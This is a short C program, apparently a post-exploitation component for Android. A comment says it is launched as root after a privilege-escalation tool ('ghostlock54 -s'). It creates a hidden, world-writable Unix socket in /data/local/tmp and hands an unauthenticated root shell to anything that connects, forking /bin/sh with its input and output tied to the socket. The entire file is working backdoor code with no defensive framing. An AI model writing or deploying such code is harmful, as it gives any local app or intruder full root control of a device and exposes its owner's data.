#define _GNU_SOURCE
#include <sys/socket.h>
#include <sys/un.h>
#include <sys/wait.h>
#include <sys/stat.h>
#include <unistd.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <signal.h>
#include <fcntl.h>
#include <errno.h>

#define SOCK_PATH "/data/local/tmp/.sud.sock"

int main(void) {
    /* 以 root 运行（由 ghostlock54 -s 提权后 exec） */
    umask(0);
    signal(SIGPIPE, SIG_IGN);
    signal(SIGCHLD, SIG_IGN);
    signal(SIGHUP, SIG_IGN);
    unlink(SOCK_PATH);
    int ls = socket(AF_UNIX, SOCK_STREAM, 0);
    if (ls < 0) return 11;
    struct sockaddr_un a;
    memset(&a, 0, sizeof(a));
    a.sun_family = AF_UNIX;
    strncpy(a.sun_path, SOCK_PATH, sizeof(a.sun_path)-1);
    if (bind(ls, (struct sockaddr*)&a, sizeof(a)) < 0) return 12;
    chmod(SOCK_PATH, 0777);
    if (listen(ls, 16) < 0) return 13;
    for (;;) {
        int cs = accept(ls, NULL, NULL);
        if (cs < 0) continue;
        pid_t p = fork();
        if (p == 0) {
            close(ls);
            dup2(cs, 0); dup2(cs, 1); dup2(cs, 2);
            if (cs > 2) close(cs);
            setenv("PATH", "/data/local/tmp:/sbin:/system/sbin:/system/bin:/system/xbin", 1);
            execl("/system/bin/sh", "sh", NULL);
            _exit(127);
        }
        close(cs);
    }
    return 0;
}